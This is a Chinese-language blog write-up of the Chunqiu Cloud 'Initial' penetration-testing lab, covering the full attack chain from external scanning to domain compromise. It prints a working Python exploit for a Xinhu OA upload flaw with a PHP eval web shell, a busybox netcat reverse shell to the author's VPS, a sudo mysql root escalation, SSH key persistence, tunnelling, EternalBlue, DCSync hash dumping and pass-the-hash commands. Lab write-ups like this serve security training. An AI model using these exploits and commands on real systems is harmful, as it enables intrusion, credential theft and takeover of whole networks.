---
title: "Initial"
date: 2026-05-14T12:56:46+08:00
draft: false
description: "春秋云境 Initial 靶场渗透记录：从外网打点、提权到内网域渗透的完整攻击链"
categories: ["靶机复盘"]
tags: ["春秋云境", "内网渗透", "域渗透"]
---

![image-20260513081132555](Initial/image-20260513081132555.png)

挺高兴的，哈哈哈，获得了一枚徽章。

## 信息收集

### 端口扫描

```sh
warn@kali:/tmp/123$ nmap 39.98.109.164 --min-rate 10000
Starting Nmap 7.95 ( https://nmap.org ) at 2026-05-13 08:17 CST
Nmap scan report for 39.98.109.164
Host is up (0.0096s latency).
Not shown: 998 filtered tcp ports (no-response)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 0.49 seconds
```

### 指纹信息识别

```sh
warn@kali:/tmp/123$ nmap 39.98.109.164 --min-rate 10000 -p 22,80 -A
Starting Nmap 7.95 ( https://nmap.org ) at 2026-05-13 08:17 CST
Nmap scan report for 39.98.109.164
Host is up (0.0061s latency).

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.5 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 12:72:4e:2e:18:e1:a6:05:e5:c2:e3:98:83:23:45:33 (RSA)
|   256 e1:0e:ea:8d:db:85:01:49:88:50:d1:02:0b:34:44:66 (ECDSA)
|_  256 e2:af:1e:6b:e6:a9:33:05:b0:ff:18:34:ef:39:de:90 (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: Bootstrap Material Admin
|_http-server-header: Apache/2.4.41 (Ubuntu)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Aggressive OS guesses: DD-WRT v24-sp2 (Linux 2.4.37) (97%), Microsoft Windows XP SP3 or Windows 7 or Windows Server 2012 (97%), Actiontec MI424WR-GEN3I WAP (96%), Microsoft Windows XP SP3 (95%), VMware Player virtual NAT device (95%), Linux 3.2 (93%), Linux 4.4 (93%), BlueArc Titan 2100 NAS device (90%)
No exact OS matches for host (test conditions non-ideal).
Network Distance: 2 hops
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

TRACEROUTE (using port 80/tcp)
HOP RTT     ADDRESS
1   0.09 ms 192.168.174.2
2   0.12 ms 39.98.109.164

OS and Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 15.71 seconds
warn@kali:/tmp/123$ fscan -h 39.98.109.164                    

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
39.98.109.164:80 open
39.98.109.164:22 open
[*] alive ports len is: 2
start vulscan
[*] WebTitle http://39.98.109.164      code:200 len:5578   title:Bootstrap Material Admin
[+] PocScan http://39.98.109.164 poc-yaml-thinkphp5023-method-rce poc1
```

扫到一个漏洞：`poc-yaml-thinkphp5023-method-rce`。

## 漏洞利用

通过`ThinkphpGUI`工具进行`getshell`:

![image-20260513082512732](Initial/image-20260513082512732.png)

通过蚁剑连接：

![image-20260513082808055](Initial/image-20260513082808055.png)

蚁剑的虚拟终端功能不全，反向shell：

![image-20260513083304043](Initial/image-20260513083304043.png)

目标靶机确实有`busybox`，通过 `busybox` 的 `nc` 命令进行反向shell:

![image-20260513083506449](Initial/image-20260513083506449.png)

```sh
ubuntu@VM-0-3-ubuntu:~$ nc -lvnp 39666
Listening on 0.0.0.0 39666
Connection received on 39.98.109.164 41048
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
```

## 优化反向shell

```sh
script -qc /bin/bash /dev/null
www-data@ubuntu-web01:/var/www/html$ ^Z
[1]+  Stopped                 nc -lvnp 39666
ubuntu@VM-0-3-ubuntu:~$ stty raw -echo; fg
nc -lvnp 39666
              reset
reset: unknown terminal type unknown
Terminal type? xterm
www-data@ubuntu-web01:/var/www/html$ export SHELL=/bin/bash
www-data@ubuntu-web01:/var/www/html$ export TERM=xterm
```

## 系统信息枚举

```sh
www-data@ubuntu-web01:/var/www/html$ sudo -l
Matching Defaults entries for www-data on ubuntu-web01:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User www-data may run the following commands on ubuntu-web01:
    (root) NOPASSWD: /usr/bin/mysql
```

`sudo -l`，发现`mysql`，gtfobins搜索有关提权方法：

![image-20260513084534509](Initial/image-20260513084534509.png)

## 权限提升

```sh
www-data@ubuntu-web01:/var/www/html$ sudo mysql -e "\! /bin/bash"
root@ubuntu-web01:/var/www/html# id
uid=0(root) gid=0(root) groups=0(root)
```

## 权限维持

```sh
root@ubuntu-web01:/var/www/html# cd
root@ubuntu-web01:~# cd .ssh
root@ubuntu-web01:~/.ssh# ssh-keygen
Generating public/private rsa key pair.
Enter file in which to save the key (/root/.ssh/id_rsa): 
Enter passphrase (empty for no passphrase): 
Enter same passphrase again: 
Your identification has been saved in /root/.ssh/id_rsa
Your public key has been saved in /root/.ssh/id_rsa.pub
The key fingerprint is:
SHA256:CLSQGeu4/7kl2CDuKlP78nN3PlFpfFhjDPrS9dhS3VA root@ubuntu-web01
The key's randomart image is:
+---[RSA 3072]----+
|  o+.       .o..E|
|  o+ .     .  =.o|
|  . o     .. =..+|
| o   . .   o*..= |
|o o   . S .oo.o o|
|.o.+      ..   . |
|.o..o .    .     |
|+.o .+. . o      |
|+o.=*+ . o..     |
+----[SHA256]-----+
root@ubuntu-web01:~/.ssh# cat id_rsa.pub > authorized_keys 
root@ubuntu-web01:~/.ssh# python3 -m http.server
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
# kali
warn@kali:/tmp/123$ curl http://39.98.109.164:8000/id_rsa -O
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100  2602  100  2602    0     0  40287      0 --:--:-- --:--:-- --:--:-- 40030
                                                          
warn@kali:/tmp/123$ ls -al
total 8
drwxrwxr-x  2 warn warn   80 May 13 08:51 .
drwxrwxrwt 20 root root  500 May 13 08:39 ..
-rw-rw-r--  1 warn warn 2602 May 13 08:51 id_rsa
-rw-rw-r--  1 warn warn  205 May 13 08:20 result.txt
                                                 
warn@kali:/tmp/123$ chmod 600 id_rsa  
warn@kali:/tmp/123$ ssh root@39.98.109.164 -p 22 -i ./id_rsa
The authenticity of host '39.98.109.164 (39.98.109.164)' can't be established.
ED25519 key fingerprint is SHA256:Yld/eBvvIMQDR/BNSseIDH04TQTdK4hCK5P0jWluKAI.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '39.98.109.164' (ED25519) to the list of known hosts.
Welcome to Ubuntu 20.04.4 LTS (GNU/Linux 5.4.0-110-generic x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage
Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.


Welcome to Alibaba Cloud Elastic Compute Service !

No mail.
Last login: Mon Jun  6 16:23:30 2022 from 172.19.0.251
root@ubuntu-web01:~# 
root@ubuntu-web01:~# cat flag/*
 ██     ██ ██     ██       ███████   ███████       ██     ████     ██   ████████ 
░░██   ██ ░██    ████     ██░░░░░██ ░██░░░░██     ████   ░██░██   ░██  ██░░░░░░██
 ░░██ ██  ░██   ██░░██   ██     ░░██░██   ░██    ██░░██  ░██░░██  ░██ ██      ░░ 
  ░░███   ░██  ██  ░░██ ░██      ░██░███████    ██  ░░██ ░██ ░░██ ░██░██         
   ██░██  ░██ ██████████░██      ░██░██░░░██   ██████████░██  ░░██░██░██    █████
  ██ ░░██ ░██░██░░░░░░██░░██     ██ ░██  ░░██ ░██░░░░░░██░██   ░░████░░██  ░░░░██
 ██   ░░██░██░██     ░██ ░░███████  ░██   ░░██░██     ░██░██    ░░███ ░░████████ 
░░     ░░ ░░ ░░      ░░   ░░░░░░░   ░░     ░░ ░░      ░░ ░░      ░░░   ░░░░░░░░  

Congratulations!!! You found the first flag, the next flag may be in a server in the internal network.

flag01: flag{60b53231-
```

现在已经完全攻下一台机器，开始进行内网的横向移动：

## 内网信息收集

上传fscan到目标靶机，进行内网扫描：

```sh
root@ubuntu-web01:~# ip a
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
2: eth0: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc mq state UP group default qlen 1000
    link/ether 00:16:3e:2d:3d:f8 brd ff:ff:ff:ff:ff:ff
    inet 172.22.1.15/16 brd 172.22.255.255 scope global dynamic eth0
       valid_lft 1892156866sec preferred_lft 1892156866sec
    inet6 fe80::216:3eff:fe2d:3df8/64 scope link 
       valid_lft forever preferred_lft forever
root@ubuntu-web01:~# ./fscan -h 172.22.1.0/24

   ___                              _    
  / _ \     ___  ___ _ __ __ _  ___| | __ 
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <    
\____/     |___/\___|_|  \__,_|\___|_|\_\   
                     fscan version: 1.8.4
start infoscan
(icmp) Target 172.22.1.15     is alive
(icmp) Target 172.22.1.2      is alive
(icmp) Target 172.22.1.18     is alive
(icmp) Target 172.22.1.21     is alive
[*] Icmp alive hosts len is: 4
172.22.1.15:22 open
172.22.1.15:80 open
172.22.1.18:3306 open
172.22.1.18:445 open
172.22.1.21:445 open
172.22.1.2:445 open
172.22.1.21:139 open
172.22.1.2:139 open
172.22.1.18:139 open
172.22.1.21:135 open
172.22.1.2:135 open
172.22.1.18:135 open
172.22.1.18:80 open
172.22.1.2:88 open
[*] alive ports len is: 14
start vulscan
[*] WebTitle http://172.22.1.15        code:200 len:5578   title:Bootstrap Material Admin
[*] NetInfo 
[*]172.22.1.18
   [->]XIAORANG-OA01
   [->]172.22.1.18
[*] NetInfo 
[*]172.22.1.2
   [->]DC01
   [->]172.22.1.2
[*] NetInfo 
[*]172.22.1.21
   [->]XIAORANG-WIN7
   [->]172.22.1.21
[*] OsInfo 172.22.1.2   (Windows Server 2016 Datacenter 14393)
[+] MS17-010 172.22.1.21        (Windows Server 2008 R2 Enterprise 7601 Service Pack 1)
[*] NetBios 172.22.1.2      [+] DC:DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393
[*] NetBios 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1
[*] NetBios 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600
[*] WebTitle http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login
[*] WebTitle http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统
[+] PocScan http://172.22.1.15 poc-yaml-thinkphp5023-method-rce poc1
已完成 14/14
[*] 扫描结束,耗时: 8.626286221s
```

内网主机：

* `NetBios 172.22.1.2      [+] DC:DC01.xiaorang.lab             Windows Server 2016 Datacenter 14393`: 这是域控制器，`DC:域控制器，DC01:机器名称`
* `NetBios 172.22.1.21     XIAORANG-WIN7.xiaorang.lab          Windows Server 2008 R2 Enterprise 7601 Service Pack 1`
* `NetBios 172.22.1.18     XIAORANG-OA01.xiaorang.lab          Windows Server 2012 R2 Datacenter 9600`

剩下两个为域内主机。

漏洞：

* `[+] MS17-010 172.22.1.21        (Windows Server 2008 R2 Enterprise 7601 Service Pack 1)`: 172.22.1.21 存在 `MS17-010` 漏洞。

网站：

* `WebTitle http://172.22.1.18        code:302 len:0      title:None 跳转url: http://172.22.1.18?m=login`
* `WebTitle http://172.22.1.18?m=login code:200 len:4012   title:信呼协同办公系统`

我们的目标就是这三个域内主机拿下。

## 搭建代理

这里推荐[Stowaway](https://github.com/ph4ntonn/Stowaway/releases/tag/v2.2)，这个比较稳定。

获取目标靶机的主机信息：

```sh
root@ubuntu-web01:~# uname -a
Linux ubuntu-web01 5.4.0-110-generic #124-Ubuntu SMP Thu Apr 14 19:46:19 UTC 2022 x86_64 x86_64 x86_64 GNU/Linux
```

上传` linux_x64_agent `到目标靶机，上传`linux_x64_admin`到自己的VPS上。

```sh
# VPS
ubuntu@VM-0-3-ubuntu:~$ chmod +x linux_x64_admin 
ubuntu@VM-0-3-ubuntu:~$ ./linux_x64_admin -l 1234 -s 123456
[*] Starting admin node on port 1234

    .-')    .-') _                  ('\ .-') /'  ('-.      ('\ .-') /'  ('-.                 
   ( OO ). (  OO) )                  '.( OO ),' ( OO ).-.   '.( OO ),' ( OO ).-.             
   (_)---\_)/     '._  .-'),-----. ,--./  .--.   / . --. /,--./  .--.   / . --. /  ,--.   ,--.
   /    _ | |'--...__)( OO'  .-.  '|      |  |   | \-.  \ |      |  |   | \-.  \    \  '.'  / 
   \  :' '. '--.  .--'/   |  | |  ||  |   |  |,.-'-'  |  ||  |   |  |,.-'-'  |  | .-')     /  
    '..'''.)   |  |   \_) |  |\|  ||  |.'.|  |_)\| |_.'  ||  |.'.|  |_)\| |_.'  |(OO  \   /   
   .-._)   \   |  |     \ |  | |  ||         |   |  .-.  ||         |   |  .-.  | |   /  /\_  
   \       /   |  |      ''  '-'  '|   ,'.   |   |  | |  ||   ,'.   |   |  | |  | '-./  /.__) 
    '-----'    '--'        '-----' '--'   '--'   '--' '--''--'   '--'   '--' '--'   '--'      
                                    { v2.2  Author:ph4ntom }
[*] Waiting for new connection...
# 目标靶机
root@ubuntu-web01:~# chmod +x linux_x64_agent 
root@ubuntu-web01:~# ./linux_x64_agent -c 你自己vps的IP:1234 -s 123456 --reconnect 5
2026/05/13 09:30:10 [*] Starting agent node actively.Connecting to 119.28.21.151:1234.Reconnecting every 5 seconds
# VPS
(admin) >> detail
Node[0] -> IP: 39.98.109.164:53208  Hostname: ubuntu-web01  User: root
Memo: 

(admin) >> use 0
(node 0) >> socks 18080
[*] Trying to listen on 0.0.0.0:18080......
[*] Waiting for agent's response......
[*] Socks start successfully!
```

windows 搭建代理，使用`Proxifier`:

profile -> proxy servers 设置代理。

![image-20260513093722704](Initial/image-20260513093722704.png)

`profile` -> `proxification rules` 设置 代理规则，先将自己的用浏览器放入允许的应用内，默认规则改为直连：

![image-20260513094214326](Initial/image-20260513094214326.png)

代理好后的效果就是：

![image-20260513094318030](Initial/image-20260513094318030.png)

## 172.22.1.18 渗透

`信呼协同办公系统v2.2.8` 存在上传文件漏洞。

用户为: `admin`，密码为：`admin123`。（运行 python 前，先将 `python.exe` 加入到 `Proxifier` 的规则里去）。

exp:

```python
import requests


session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',  # 这里为用户名的base64编码
    'adminpass': 'YWRtaW4xMjM=', # 这里为密码的base64编码
    'yanzm': ''
} # 剩下的都不要修改


r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open('cmd.php', 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']

url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?cmd=system('whoami');")
print(r.text)
```

```php
<?php eval($_POST['cmd']); ?>
```

运行结果：

```
D:\wArn\code-environment\python\python.exe D:\wArn\code\python\test7.py 
<br />
<b>Notice</b>:  Undefined index: cmd in <b>C:\phpStudy\PHPTutorial\WWW\upload\2026-05\13_09505351.php</b> on line <b>1</b><br />
```

在`proxifier`将蚁剑也放入到代理规则中。

![image-20260513095453124](Initial/image-20260513095453124.png)

在`C:/Users/Administrator/flag/flag02.txt` 发现flag：

```
 ___    ___ ___  ________  ________  ________  ________  ________   ________     
|\  \  /  /|\  \|\   __  \|\   __  \|\   __  \|\   __  \|\   ___  \|\   ____\    
\ \  \/  / | \  \ \  \|\  \ \  \|\  \ \  \|\  \ \  \|\  \ \  \\ \  \ \  \___|    
 \ \    / / \ \  \ \   __  \ \  \\\  \ \   _  _\ \   __  \ \  \\ \  \ \  \  ___  
  /     \/   \ \  \ \  \ \  \ \  \\\  \ \  \\  \\ \  \ \  \ \  \\ \  \ \  \|\  \ 
 /  /\   \    \ \__\ \__\ \__\ \_______\ \__\\ _\\ \__\ \__\ \__\\ \__\ \_______\
/__/ /\ __\    \|__|\|__|\|__|\|_______|\|__|\|__|\|__|\|__|\|__| \|__|\|_______|
|__|/ \|__|                                                                      


flag02: 2ce3-4813-87d4-

Awesome! ! ! You found the second flag, now you can attack the domain controller.
```

## 172.22.1.21 渗透

> 打到一半，腾讯云把我的云服务器收回了，环境也关闭了。新的IP：`39.98.115.41`

`DCSync`原理 :  

`DCSync` 是 `mimikatz` 的一个功能，能够模拟域控制器并从域控制器通过域数据同步复制的方式获取正在运行的合法域控制器上的数值。

> `DCSync`攻击不适用于只读域控制器(`RODC`)，在默认情况下，只有Administrators、Domain Controllers、Enterprise Domain Admins组内的用户和域控制器的机器账户才有执行`DCSync`操作的权限。

`DCSync`操作权限

* `DS-Replication-Get-Changes`
* `DS-Replication-Get-Changes-All`
* 有些环境还会检查 `DS-Replication-Get-Changes-In-Filtered-Set`

如果拥有了上面这些权限，可以做`DCSync`。

利用`ms17-010/EternalBlue`漏洞攻击 `172.22.1.21`，拿到一个`Windows x64` 的 `Meterpreter` 会话，加载 `Meterpreter` 的 `kiwi` 扩展，利用`kiwi_cmd`执行`DCSync`攻击，获取域内所有账户的`NThash`。

```sh
msf > search ms17-010
```

![image-20260513131420916](Initial/image-20260513131420916.png)

```sh
msf > use exploit/windows/smb/ms17_010_eternalblue

msf exploit(windows/smb/ms17_010_eternalblue) > set payload windows/x64/meterpreter/bind_tcp_uuid

msf exploit(windows/smb/ms17_010_eternalblue) > set RHOSTS 172.22.1.21

msf exploit(windows/smb/ms17_010_eternalblue) > exploit
```

成功后会进入`meterpreter>`会话，接着执行下面命令：

```cmd
load kiwi
# 这是加载 Meterpreter 会话的 kiwi 扩展
# 把相关代码加载到当前进程内存中，再调用对应功能
kiwi_cmd "lsadump::dcsync /domain:xiaorang.lab /all /csv"
```

获取所有用户的hash，取出域管理员Administrator的hash值，hash为：`10cf89a850fb1cdbe6bb432b859164c8`

## 172.22.1.2 渗透

这里利用`Pass The Hash`，原理如下：

在windows系统中，通常使用`NTLM`进行身份认证；`NTLM` 认证不使用明文口令，而是使用口令加密后的hash值，hash值由系统`API`生成，hash分为`LM hash`和`NT hash`，从windows vista和windows Server 2008 开始，微软默认禁用`LM hash`；如果攻击者获得了hash，利用以获取的身份凭证(hash)就能够在身份验证的时候模拟该用户。

172.22.1.21 获取了 Administrator 的 hash 值，我们就利用Administrator的身份通过`psexec`向`172.22.1.2` 主机远程创建/启动服务来执行payload。

```sh
use exploit/windows/smb/psexec

msf exploit(windows/smb/psexec) > set payload windows/x64/meterpreter/bind_tcp

msf exploit(windows/smb/psexec) > set RHOSTS 172.22.1.2

msf exploit(windows/smb/psexec) > set SMBUser Administrator

msf exploit(windows/smb/psexec) > set SMBPass aad3b435b51404eeaad3b435b51404ee:10cf89a850fb1cdbe6bb432b859164c8
# 这里aad3b435b51404eeaad3b435b51404ee用于占位，现代很多 Windows 默认禁用了LM Hash,但很多工具仍然要求按 `LM:NT` 格式传参，所以`LM`位填成这个固定值即可.
msf exploit(windows/smb/psexec) > set SMBDomain xiaorang.lab

msf exploit(windows/smb/psexec) > exploit
```

![image-20260513162840057](Initial/image-20260513162840057.png)

漏洞利用失败了，排查后发现是`powershell`这个被攻击目标的问题，换一个目标即可。

```sh
set target 2
```

![image-20260513174020613](Initial/image-20260513174020613.png)

```cmd
C:\Windows\system32>dir C:\*flag* /s /b
dir C:\*flag* /s /b
C:\Program Files (x86)\Alibaba\Aegis\PythonLoader\third_party\pymysql\constants\FLAG.py
C:\Users\Administrator\flag
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\flag.lnk
C:\Users\Administrator\AppData\Roaming\Microsoft\Windows\Recent\flag03.txt.lnk
C:\Users\Administrator\flag\flag03.txt
C:\Windows\WinSxS\amd64_productivity-oim_31bf3856ad364e35_10.0.14393.0_none_6f46259ea3883b9c\ClearRegionChangeFlag.exe
C:\Windows\WinSxS\amd64_productivity-oim_31bf3856ad364e35_10.0.14393.4046_none_b79ce444e75e7cc6\ClearRegionChangeFlag.exe

C:\Windows\system32>cd C:\Users\Administrator\flag
cd C:\Users\Administrator\flag

C:\Users\Administrator\flag>dir
dir
 �������� C ��еľ�ûû��б�ǩǩ��
 ����������к�����  4659-5697

 C:\Users\Administrator\flag ���Ŀ¼

2022/06/05  21:09    <DIR>          .
2022/06/05  21:09    <DIR>          ..
2022/06/05  21:10               633 flag03.txt
               1 ����ļ�            633 ��ֽ�
               2 ��Ŀ¼ 27,777,961,984 ���������ֽ�

C:\Users\Administrator\flag>type flag03.txt
type flag03.txt
           ___   ___                                                             
 \\ / /       / /    // | |     //   ) ) //   ) )  // | |     /|    / / //   ) ) 
  \  /       / /    //__| |    //   / / //___/ /  //__| |    //|   / / //        
  / /       / /    / ___  |   //   / / / ___ (   / ___  |   // |  / / //  ____   
 / /\\     / /    //    | |  //   / / //   | |  //    | |  //  | / / //    / /   
/ /  \\ __/ /___ //     | | ((___/ / //    | | //     | | //   |/ / ((____/ /    


flag03: e8f88d0d43d6}

Unbelievable! ! You found the last flag, which means you have full control over the entire domain network.
```

## 攻击链总结

* 信息收集阶段：`nmap` 端口扫描发现 `22/ssh 80/http`，`fscan` 进行漏洞扫描发现 `thinkphp5023-method-rce`漏洞。
* 漏洞利用阶段：`thinkphpGUI`工具向目标靶机写入`peiqi.php`木马文件，通过蚁剑连接，进入虚拟终端进行反向shell连接：`busybox nc vpsIP port -e /bin/bash`，`vps`获取到目标靶机的shell后，进行优化，将shell升级为全交互式shell。
* 系统信息枚举阶段：通过`sudo -l`检查，发现该用户可以 以root权限执行`mysql`命令，`gtfobins` 查看 `mysql` 的 提权手法，可以通过`mysql -e "\! /bin/bash"`
* 权限提升阶段：`sudo mysql -e "\! /bin/bash"`，获取root权限.
* 权限维持阶段：现在的shell不是很稳定，如果结束`busybox nc`的进程，shell可能会断开，通过`ssh-keygen` 生成一对公私钥文件，用公钥覆盖`authorized_key`的内容，通过`python -m http.server`暴露当前路径，下载私钥，后面就可以通过私钥进行登陆。
* 内网信息收集阶段：上传`fscan`到目标靶机，扫描内网，发现还存在三台主机，`172.22.1.2`对应的主机 为域控制器，`172.22.1.18`和`172.22.1.21`为域内主机，`172.22.1.21`存在`MS17-010`，`172.22.1.18`存在一个网站。
* 代理搭建阶段：有两套方案，1. 通过`frp`搭建代理，云服务器并不会将`frp`视为恶意文件，这是它的一个优点。2.通过`stowaway`搭建代理，云服务器会将其检测为恶意文件，并收回这个云服务器，这真把我恶心坏了。
* `172.22.1.18` 主机渗透：存在一个`信呼协同办公系统`的网站，搜索发现`v2.2.8`存在文件上传漏洞，通过exp向172.22.1.18上传木马文件，通过蚁剑连接获取172.22.1.18的`cmd`，并获取flag2。
* `172.22.1.21` 主机渗透：利用`metasploit`的`ms17-010/EternalBlue`进行攻击，利用成功后会进入`meterpreter`会话，加载kiwi模块，进行`DCSync`攻击获取 域管理员的`NThash`值。
* `172.22.1.2` 主机渗透：获取了 域管理员的 `NThash` 值，我们就可以以域管理员的身份通过`psexec`在`172.22.1.2`创建或启动服务执行我们的payload，获取`meterpreter`会话，获取域控制器的权限，到此所有机器都被我们攻陷。

## 工具

这里只写了不熟悉的工具：

* `metasploit`
* `fscan` 
* `frp`
* `stowaway`
